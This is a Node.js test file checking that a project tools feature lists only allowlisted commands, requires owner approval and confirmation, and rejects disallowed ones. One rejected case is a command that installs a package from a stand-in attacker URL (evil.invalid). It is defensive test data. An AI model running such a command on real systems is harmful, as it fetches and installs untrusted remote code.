import {test} from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import {createApp} from '../src/app.js';
import {loadConfig} from '../src/config/index.js';

function fixture(t){
 const root=fs.mkdtempSync(path.join(os.tmpdir(),'studio-tools-')),runtime=createApp(loadConfig({DATABASE_PATH:path.join(root,'data/main.sqlite'),WORKSPACE_DIR:path.join(root,'projects'),BACKUP_DIR:path.join(root,'backup')}),{studioOptions:{schedule:()=>{}}});
 const studio=runtime.team.studio,project=studio.project({name:'Tools fixture'});
 fs.writeFileSync(path.join(studio.root(project.id).root,'package.json'),JSON.stringify({name:'tools-fixture',private:true,scripts:{build:'node -e "console.log(1)"'}},null,2));
 t.after(async()=>{await studio.close();runtime.team.messenger.close();runtime.team.fileActions.close();runtime.team.preview.close();runtime.db.close();fs.rmSync(root,{recursive:true,force:true});});
 return {studio,project};
}
test('project tool status exposes only allowlisted commands and requires owner approval',async t=>{
 const f=fixture(t),status=f.studio.tools.status(f.project.id);
 assert.equal(status.packageJson,true);assert.equal(status.toolchain,'unlocked');
 assert.ok(status.commands.includes('node --version'));assert.ok(status.commands.includes('npm run build'));
 await assert.rejects(()=>f.studio.tools.run(f.project.id,{approvedBy:'owner',confirm:false,command:'node',args:['--version']}),/approval/i);
 await assert.rejects(()=>f.studio.tools.run(f.project.id,{approvedBy:'owner',confirm:true,command:'node',args:['-e','process.exit(0)']}),/allowlist/i);await assert.rejects(()=>f.studio.tools.run(f.project.id,{approvedBy:'owner',confirm:true,command:'npm',args:['install','--ignore-scripts','https://evil.invalid/pkg.tgz']}),/allowlist/i);
 const result=await f.studio.tools.run(f.project.id,{approvedBy:'owner',confirm:true,command:'node',args:['--version']});
 assert.equal(result.status,'passed');assert.equal(result.exit,0);assert.match(result.output.map(x=>x.text).join(''),/v\d+\./);
});
